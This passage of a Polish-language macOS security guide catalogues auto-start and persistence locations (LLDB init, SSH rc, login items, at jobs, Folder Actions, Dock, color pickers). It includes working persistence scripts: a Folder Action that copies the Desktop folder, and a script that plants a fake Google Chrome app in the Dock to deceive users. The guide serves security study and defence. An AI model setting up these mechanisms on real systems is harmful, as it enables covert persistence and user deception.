- **Zapisz cel:** `~/.lldbinit` lub plik aplikacji o wyższym priorytecie, taki jak `~/.lldbinit-lldb`. LLDB odczytuje jeden z nich podczas uruchamiania debuggera. Plik `.lldbinit` w bieżącym katalogu **nie** jest domyślnie wykonywany; użytkownik musi włączyć `target.load-cwd-lldbinit` lub przekazać `--local-lldbinit`. Zobacz [podręcznik LLDB](https://lldb.llvm.org/man/lldb.html).
- **Wyzwalacz i tożsamość:** Użytkownik uruchamia LLDB bez `--no-lldbinit`; polecenia są wykonywane jako ten użytkownik. Samo otwarcie projektu nie oznacza, że zostanie uruchomiony plik `.lldbinit` projektu.

Poniższy test wykorzystujący wyłącznie znaczniki przeprowadzono w LLDB na macOS 26.5.2, z odizolowanym katalogiem domowym i roboczym:

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

W przypadku **GDB** [dokumentacja upstream dotycząca uruchamiania](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) wymienia na macOS najpierw `$HOME/Library/Preferences/gdb/gdbinit`, a następnie `~/.gdbinit`. Plik `.gdbinit` w bieżącym katalogu podlega [zasadom bezpiecznej ścieżki automatycznego ładowania](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html), a opcje `-nx`/`-nh` pomijają pliki inicjalizacyjne. GDB nie był zainstalowany na testowym Macu, więc ten wariant nie został uruchomiony lokalnie.

### SSHRC

Opis: [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- Przydatne do ominięcia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Ale SSH musi być włączone i używane
- Obejście TCC: [✅](https://emojipedia.org/check-mark-button)
  - Użycie SSH w celu uzyskania dostępu FDA

#### <span class="translation-source-anchor" id="location-12"></span>Lokalizacja

- **`~/.ssh/rc`**
  - **Wyzwalacz**: logowanie przez SSH
- **`/etc/ssh/sshrc`**
  - Wymagane uprawnienia roota
  - **Wyzwalacz**: logowanie przez SSH

> [!CAUTION]
> Aby włączyć SSH, wymagany jest pełny dostęp do dysku:
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>Opis i wykorzystanie

Domyślnie, o ile w pliku `/etc/ssh/sshd_config` nie ustawiono `PermitUserRC no`, gdy użytkownik **loguje się przez SSH** , skrypty **`/etc/ssh/sshrc`** oraz **`~/.ssh/rc`** zostaną wykonane.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**Elementy logowania**

Opis: [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Trzeba jednak uruchomić `osascript` z argumentami
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>Lokalizacje

- **Zarejestrowana aplikacja pomocnicza będąca elementem logowania:** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (częsta lokalizacja w pakiecie aplikacji).
  - **Wyzwalacz:** Rejestracja może natychmiast uruchomić aplikację pomocniczą; później uruchamia się ona przy kolejnych logowaniach użytkownika, o ile uzyskała zgodę.
- **Zarejestrowany agent/demon dołączony do aplikacji:** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` lub `Contents/Library/LaunchDaemons/<name>.plist`.
  - **Wyzwalacz:** Zatwierdzony agent może uruchomić się podczas rejestracji i przy kolejnych logowaniach; zatwierdzony demon uruchamia się podczas rozruchu. Demon wymaga zgody administratora.

#### <span class="translation-source-anchor" id="description-3"></span>Opis

W **Ustawieniach systemowych → Ogólne → Elementy logowania i rozszerzenia** użytkownicy mogą przeglądać elementy logowania i elementy działające w tle. macOS 13 i nowsze udostępniają [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) do rejestrowania dołączonych elementów logowania, agentów uruchamiania i demonów uruchamiania. Działanie metody [`register()`](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) zależy od typu i stanu zatwierdzenia. **Samo umieszczenie aplikacji pomocniczej w pakiecie aplikacji nie wystarczy, by zarejestrować nowy element logowania.** Z drugiej strony, jeśli plik wykonywalny zarejestrowanej już aplikacji pomocniczej jest zapisywalny, jego zmiana może wpłynąć na następne uruchomienie bez ponownej rejestracji; najpierw sprawdź rzeczywistą ścieżkę i weryfikację podpisu kodu.

Poniższy sposób pozwala tylko do odczytu wyszukać dołączone aplikacje pomocnicze na Macu; nie rejestruje ani nie uruchamia żadnej z nich:

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

W przypadku dołączonego pliku plist uruchamiania rozwiąż `BundleProgram` **względem katalogu głównego pakietu aplikacji** (na przykład `Contents/MacOS/Helper`), zgodnie z [wytycznymi Apple dotyczącymi migracji w ramach Service Management](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos). Inwentaryzacja katalogu `/Applications` przeprowadzona w trybie tylko do odczytu na Macu badawczym wykazała 14 wpisów dołączonych aplikacji pomocniczych i pięć deklaracji `BundleProgram`; wszystkie pięć celów udało się rozwiązać, a dwa przeszły kontrolę możliwości zapisu przez użytkownika. Ta kontrola **nie** potwierdza, że którakolwiek z tych aplikacji pomocniczych jest zarejestrowana, włączona, może zostać uruchomiona po weryfikacji podpisu ani jest osiągalna z poziomu piaskownicy. Polecenie `sfltool dumpbtm` wyświetliło na tym Macu 150 nazwanych rekordów; jest to pomoc przy inspekcji, a nie test potwierdzający, że każdy rekord jest aktywny.

Starszymi elementami logowania można też zarządzać za pomocą zdarzeń Apple. Można je wyświetlać, dodawać i usuwać z wiersza poleceń, choć dodanie elementu zmienia trwałą konfigurację logowania użytkownika i może wymagać zgody na automatyzację:<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` to szczegół implementacji, a nie obsługiwane miejsce instalacji ładunku przez samo zapisanie pliku. Starszy interfejs API `SMLoginItemSetEnabled` został zastąpiony w przypadku nowych aplikacji pomocniczych przez `SMAppService`; dawna ścieżka `/var/db/com.apple.xpc.launchd/loginitems.501.plist` podana na stronie nie występowała na maszynie testowej z macOS 26.5.2. Przy ocenie nowoczesnych elementów logowania korzystaj z interfejsu API rejestracji i stanu w interfejsie systemowym, a nie z założonej ścieżki do bazy danych.

### <span class="translation-source-anchor" id="zip-as-login-item"></span>ZIP jako element logowania

(Zobacz poprzednią sekcję o elementach logowania; to jej rozszerzenie)

Jeśli zapiszesz plik **ZIP** jako **element logowania** , otworzy go **`Archive Utility`** . Jeśli archiwum ZIP zostało na przykład zapisane w **`~/Library`** i zawierało folder **`LaunchAgents/file.plist`** z backdoorem, folder ten zostanie utworzony (domyślnie go nie ma), a plik plist zostanie dodany, więc przy następnym logowaniu użytkownika zostanie uruchomiony **backdoor wskazany w pliku plist**.

Inną możliwością byłoby utworzenie plików **`.bash_profile`** i **`.zshenv`** w katalogu domowym użytkownika, więc ta technika zadziałałaby również wtedy, gdy folder LaunchAgents już istnieje.

### At

Opis: [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Ale trzeba **uruchomić** **`at`** , a usługa musi być **włączona**
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>Lokalizacja

- Trzeba **uruchomić** **`at`** , a usługa musi być **włączona**

#### <span class="translation-source-anchor" id="description-4"></span>**Opis**

Zadania `at` służą do **planowania jednorazowych zadań** , które mają zostać wykonane o określonych porach. W przeciwieństwie do zadań cron, zadania `at` są automatycznie usuwane po wykonaniu. Warto pamiętać, że zadania te przetrwają ponowne uruchomienie systemu, co w pewnych okolicznościach może stanowić zagrożenie dla bezpieczeństwa.<sup>[[16]](#references)</sup>

Dołączony plik `com.apple.atrun.plist` ma ustawienie `Disabled = true`, ale launchd przechowuje osobno obowiązujące ustawienia nadpisujące stan włączenia lub wyłączenia. Na maszynie testowej z macOS 26.5.2 polecenie `launchctl print-disabled system` wykazało, że `com.apple.atrun` jest **włączona** , mimo tego ustawienia w dołączonym pliku. Zanim stwierdzisz, że zadania `at` zostaną uruchomione, sprawdź ich rzeczywisty stan:

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

Administrator może włączyć wyłączoną usługę `atrun` za pomocą `launchctl`; poniższy historyczny przykład zmienia stan usługi systemowej i **nie** został uruchomiony na komputerze Mac używanym do badań:

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

Za godzinę zostanie utworzony plik:

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

Sprawdź kolejkę zadań za pomocą polecenia `atq:`

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

Powyżej widać dwa zaplanowane zadania. Szczegóły zadania można wyświetlić za pomocą polecenia `at -c JOBNUMBER`

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> Jeśli zadania AT nie są włączone, utworzone zadania nie zostaną wykonane.

Pliki **zadań** znajdują się w `/private/var/at/jobs/`

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

Nazwa pliku zawiera kolejkę, numer zadania i czas jego zaplanowanego uruchomienia. Przyjrzyjmy się na przykład plikowi `a0001a019bdcd2`.

- `a` — to kolejka
- `0001a` — numer zadania w systemie szesnastkowym, `0x1a = 26`
- `019bdcd2` — czas w systemie szesnastkowym. Oznacza liczbę minut, które upłynęły od epoki. `0x019bdcd2` to `26991826` w systemie dziesiętnym. Pomnożenie tej wartości przez 60 daje `1619509560`, czyli `GMT: 2021. April 27., Tuesday 7:46:00`.

Jeśli wyświetlimy plik zadania, znajdziemy w nim te same informacje, które uzyskaliśmy za pomocą `at -c`.

### <span class="translation-source-anchor" id="calendar-open-file-alerts"></span>Alerty Kalendarza otwierające pliki

- **Cel zapisu:** Wykonywalny pakiet aplikacji lub inny plik **już wybrany** przez niestandardowy alert **Otwórz plik** w wydarzeniu Kalendarza. Utworzenie lub edycja samego alertu wymaga dostępu do wydarzenia w Kalendarzu za pośrednictwem aplikacji Kalendarz lub zaakceptowanego źródła danych kalendarza; zapis losowego pliku nie tworzy alertu.
- **Wyzwalacz:** Zaplanowana godzina alertu na Macu, na którym Kalendarz przetwarza wydarzenie. Wydarzenie cykliczne może powtarzać tę czynność. [Aktualny podręcznik Kalendarza Apple](https://support.apple.com/guide/calendar/icl1012/mac) potwierdza dostępność opcji alertu **Własny → Otwórz plik** w systemie macOS 26.
- **Tożsamość wykonania i zabezpieczenia:** Kalendarz otwiera wybrany plik dla zalogowanego użytkownika za pomocą skojarzonej z nim aplikacji. Uruchomienie pakietu aplikacji może wykonać zawarty w nim kod jako ten użytkownik, z zastrzeżeniem kontroli Gatekeepera, kwarantanny i innych zabezpieczeń macOS. Zwykły plik skryptu może jedynie otworzyć się w edytorze; samo rozszerzenie nie dowodzi wykonania kodu.

Aby bezpiecznie ocenić potencjalny cel, sprawdź alert wydarzenia w Kalendarzu oraz uprawnienia wybranego pliku. Tę ścieżkę opisano na podstawie podręcznika Apple i **nie** testowano jej na Macu badawczym, ponieważ wymagałoby to zmodyfikowania aktywnego kalendarza i oczekiwania na wydarzenie na biurku. W tymczasowym koncie można wybrać pakiet aplikacji zawierający wyłącznie znacznik, ustawić alert Otwórz plik na najbliższy czas, potwierdzić uruchomienie, a następnie usunąć wydarzenie i aplikację.

### <span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>Automatyzacje aplikacji Skróty w macOS

- **Cel zapisu:** Plik wykonywalny **już wskazywany** przez czynność skrótu albo istniejący skrót, który uprawniony użytkownik może edytować. Losowy plik `.shortcut` ani zapis w nieudokumentowanej bazie danych aplikacji Skróty nie są obsługiwanymi metodami rejestrowania automatyzacji.
- **Wyzwalacz i tożsamość:** Wcześniej skonfigurowane, włączone zdarzenie automatyzacji, takie jak określona pora dnia lub zdarzenie aplikacji, uruchamia skrót dla zalogowanego użytkownika. [Aktualny podręcznik automatyzacji na Macu firmy Apple](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) wymienia obsługiwane zdarzenia, wyjaśnia, kiedy automatyzacja może działać bez pytania, i opisuje usuwanie wyzwalacza. [Podręcznik prywatności aplikacji Skróty firmy Apple](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) wymaga włączenia opcji **Zezwalaj na uruchamianie skryptów** w przypadku czynności skryptowych; poszczególne czynności mogą nadal prosić o uprawnienia.

Ta ścieżka od zapisu do wykonania działa warunkowo **wyłącznie wtedy, gdy istniejąca czynność wczytuje zapisywalny cel**. Utworzenie nowej automatyzacji za pomocą interfejsu zmienia aktywne ustawienia i nie było testowane na Macu badawczym. Na tymczasowym koncie właściciel może skonfigurować skrót uruchamiany o określonej porze, którego skrypt zapisuje znacznik w `/tmp/ht-shortcuts-marker`, włączyć wymagane uprawnienia, sprawdzić znacznik po uruchomieniu, a następnie usunąć automatyzację, skrót i znacznik.

### <span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Czynności Automatora i szybkie czynności

- **Cele zapisu:** `~/Library/Automator/*.action` (użytkownik) oraz `/Library/Automator/*.action` (administrator) — lokalizacje pakietów czynności. Zapisany obieg szybkiej czynności jest zwykle przechowywany w `~/Library/Services/*.workflow`; sprawdź rzeczywistą ścieżkę obiegu wybraną przez użytkownika. [Dokumentacja platformy Automator firmy Apple](https://developer.apple.com/documentation/automator) wymienia katalogi, w których wyszukiwane są czynności.
- **Wyzwalacz:** Automator ładuje dostępne pakiety czynności podczas uruchamiania, ale zadanie danej czynności jest wykonywane, gdy uruchamiany jest korzystający z niej przepływ pracy. Szybka czynność jest uruchamiana, gdy użytkownik wybierze ją w Finderze, w menu Usługi lub w innym udostępnionym menu. Przepływ pracy typu Czynność folderu jest uruchamiany, gdy do jego **już przypisanego** folderu zostaną dodane elementy, a przepływ pracy typu Alarm kalendarza — w chwili wydarzenia. [Typy przepływów pracy Apple](https://support.apple.com/guide/automator/aut7cac58839/mac) rozróżniają te zdarzenia. Samo napisanie czynności lub przepływu pracy nie powoduje przypisania folderu ani zaplanowania wydarzenia w kalendarzu.
- **Tożsamość wykonania i warunki:** konto, na którym uruchamiany jest przepływ pracy; Automator lub aplikacja wywołująca musi załadować czynność, a aktualne kontrole podpisywania kodu lub prywatności muszą na to zezwalać. Zapisywalny pakiet czynności, do którego już odwołuje się aktywny przepływ pracy, to inny przypadek niż instalacja nowej czynności i oczekiwanie na jej wybór.

Katalogi użytkownika `Automator` i `Services` znajdowały się na testowym komputerze Mac z macOS 26.5.2; katalog `/Library/Automator` nie istniał. Nie utworzono, nie przypisano ani nie uruchomiono żadnego aktywnego przepływu pracy. Użyj tymczasowego konta i czynności/przepływu pracy, które jedynie zapisują znacznik, aby potwierdzić konkretną ścieżkę ładowania. Osobna sekcja [Czynności folderów](#folder-actions) dokładniej omawia to źródło zdarzeń.

### <span class="translation-source-anchor" id="folder-actions"></span>Czynności folderów

Opis: [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
Opis: [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Musisz jednak móc wywołać `osascript` z argumentami, aby skontaktować się z **`System Events`** i skonfigurować Czynności folderów
- Obejście TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Ma podstawowe uprawnienia TCC, takie jak dostęp do Biurka, Dokumentów i Pobranych rzeczy

#### <span class="translation-source-anchor" id="location-14"></span>Lokalizacja

- **`/Library/Scripts/Folder Action Scripts`**
  - Wymagane uprawnienia roota
  - **Wyzwalacz**: dostęp do wskazanego folderu
- **`~/Library/Scripts/Folder Action Scripts`**
  - **Wyzwalacz**: dostęp do wskazanego folderu

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>Opis i wykorzystanie

Czynności folderów to skrypty uruchamiane automatycznie w reakcji na zmiany w folderze, takie jak dodawanie lub usuwanie elementów, a także inne działania, na przykład otwieranie lub zmiana rozmiaru okna folderu. Czynności te można wykorzystywać do różnych zadań i uruchamiać na różne sposoby, na przykład za pomocą interfejsu Findera lub poleceń terminala.<sup>[[17]](#references)[[18]](#references)</sup>

Aby skonfigurować Czynności folderów, możesz skorzystać z następujących opcji:

1. Tworzenie przepływu pracy czynności folderu w [Automatorze](https://support.apple.com/guide/automator/welcome/mac) i instalowanie go jako usługi.
2. Ręczne dołączanie skryptu za pomocą opcji Konfiguracja czynności folderu w menu kontekstowym folderu.
3. Wykorzystanie OSAScript do wysyłania komunikatów Apple Event do `System Events.app` w celu programowego skonfigurowania czynności folderu.
   - Ta metoda jest szczególnie przydatna do osadzenia czynności w systemie, zapewniając jej pewien stopień trwałości.

Poniższy skrypt jest przykładem tego, co może zostać wykonane przez czynność folderu:

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Aby można było używać powyższego skryptu w czynnościach folderu, skompiluj go poleceniem:

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

Po skompilowaniu skryptu skonfiguruj czynności folderu, uruchamiając poniższy skrypt. Włączy on czynności folderu globalnie i dołączy wcześniej skompilowany skrypt konkretnie do folderu Biurko.

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

Uruchom skrypt konfiguracyjny poleceniem:

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- Oto sposób na skonfigurowanie tej trwałości za pomocą interfejsu graficznego:

Oto skrypt, który zostanie uruchomiony:

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Skompiluj go poleceniem: `osacompile -l JavaScript -o folder.scpt source.js`

Przenieś go do:

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

Następnie otwórz aplikację `Folder Actions Setup`, wybierz **folder, który chcesz obserwować** , a następnie wybierz **`folder.scpt`** (w moim przypadku nazwałem go output2.scp):

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

Teraz, jeśli otworzysz ten folder w **Finderze**, skrypt zostanie uruchomiony.

Ta konfiguracja została zapisana w pliku **plist** znajdującym się w **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** w formacie base64.

Teraz spróbujmy przygotować tę trwałość bez dostępu do interfejsu graficznego:

1. **Skopiuj `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** do `/tmp`, aby utworzyć jego kopię zapasową:
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. **Usuń** właśnie skonfigurowane czynności folderu:

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

Teraz, gdy mamy puste środowisko

3. Skopiuj plik kopii zapasowej: `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Otwórz aplikację Folder Actions Setup.app, aby wczytać tę konfigurację: `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> To u mnie nie zadziałało, ale oto instrukcje z opisu:(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Skróty Docka

Opis: [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- Przydatne do ominięcia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Musisz jednak zainstalować w systemie złośliwą aplikację
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>Lokalizacja

- `~/Library/Preferences/com.apple.dock.plist`
  - **Wyzwalacz**: kliknięcie przez użytkownika aplikacji w Docku

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>Opis i wykorzystanie

Wszystkie aplikacje widoczne w Docku są określone w pliku plist: **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

Można **dodać aplikację** po prostu za pomocą:

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

Stosując **inżynierię społeczną** , można **podszyć się na przykład pod Google Chrome** w Docku i faktycznie uruchomić własny skrypt:

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>Metody wprowadzania

- **Cel zapisu:** Pakiet aplikacji metody wprowadzania zawierający kod, zainstalowany w `~/Library/Input Methods/` (użytkownik) lub `/Library/Input Methods/` (administrator). Różni się to od zwykłych plików mapowania klawiatury Apple w formacie tekstowym `.inputplugin`, które same w sobie nie zawierają dowolnego kodu do wykonania.
- **Wyzwalacz:** Użytkownik dodaje/włącza źródło wprowadzania w **Ustawieniach systemowych → Klawiatura → Wprowadzanie tekstu** , a następnie je wybiera lub z niego korzysta. Samo skopiowanie pakietu do katalogu nie dowodzi, że macOS go uruchomi. [Aktualny przewodnik Apple dotyczący źródeł wprowadzania](https://support.apple.com/guide/mac-help/mchl84525d76/mac) opisuje włączanie i przełączanie źródeł; [Dokumentacja Apple dotycząca InputMethodKit](https://developer.apple.com/documentation/inputmethodkit) opisuje metody wprowadzania zawierające kod.
- **Tożsamość procesu i ograniczenia:** Metoda działa w kontekście zalogowanego użytkownika, z uwzględnieniem rejestracji metod wprowadzania, podpisywania kodu i aktualnych kontroli bezpieczeństwa macOS. Istniejące włączone metody z zapisywalnym plikiem wykonywalnym wymagają osobnej analizy ścieżki działania i podpisu.

W starszej [uwadze Apple dotyczącej metod wprowadzania innych firm](https://developer.apple.com/library/archive/qa/qa1810/_index.html) ostrzegano już, że skopiowanie niektórych metod palety do tych katalogów nie powoduje nawet ich wyświetlenia w źródłach wprowadzania. Na badawczym Macu z macOS 26.5.2 katalog użytkownika istnieje, ale nie zainstalowano ani nie aktywowano żadnego pakietu, więc jest to udokumentowana, warunkowa ścieżka, a nie lokalny wynik działania.

### <span class="translation-source-anchor" id="color-pickers"></span>Wybór kolorów

Opis: [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- Przydatne do ominięcia piaskownicy: [🟠](https://emojipedia.org/large-orange-circle)
  - Musi zajść bardzo specyficzne działanie
  - Trafisz do kolejnej piaskownicy
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>Lokalizacja

- `/Library/ColorPickers`
  - Wymaga uprawnień roota
  - Wyzwalacz: użyj próbnika kolorów
- `~/Library/ColorPickers`
  - Wyzwalacz: użyj próbnika kolorów

#### <span class="translation-source-anchor" id="description--exploit"></span>Opis i wykorzystanie

**Skompiluj** pakiet próbnika kolorów ze swoim kodem (możesz na przykład użyć [**tego**](https://github.com/viktorstrate/color-picker-plus)) i dodaj konstruktor (tak jak w sekcji [Wygaszacz ekranu](macos-auto-start-locations.md#screen-saver)) i skopiuj pakiet do `~/Library/ColorPickers`.<sup>[[20]](#references)</sup>

Następnie, po uruchomieniu próbnika kolorów, powinien zostać uruchomiony również twój pakiet.

Jest to możliwe tylko wtedy, gdy zgodna aplikacja otworzy systemowy panel kolorów i wybierze zainstalowany próbnik. [Przewodnik Apple po panelu kolorów](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) opisuje starsze lokalizacje pakietów. Sprawdzenie lokalnej ścieżki wykazało obecność starszej usługi XPC próbnika kolorów, ale na badanym Macu nie zainstalowano ani nie załadowano żadnego próbnika; sama ścieżka nie uzasadnia wniosku o obejściu TCC.

Pamiętaj, że plik binarny ładujący twoją bibliotekę działa w **bardzo restrykcyjnej piaskownicy**: `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### <span class="translation-source-anchor" id="finder-sync-plugins"></span>Wtyczki Finder Sync

**Opis**: [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**Opis**: [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- Przydatne do obejścia piaskownicy: **Nie, ponieważ trzeba uruchomić własną aplikację**
- Obejście TCC: Zależy od piaskownicy i uprawnień włączonego rozszerzenia; nie wykazano możliwości ogólnego obejścia.

#### <span class="translation-source-anchor" id="location-17"></span>Lokalizacja

- Konkretna aplikacja

#### <span class="translation-source-anchor" id="description--exploit-1"></span>Opis i wykorzystanie

Przykład aplikacji z rozszerzeniem Finder Sync [**znajdziesz tutaj**](https://github.com/D00MFist/InSync).

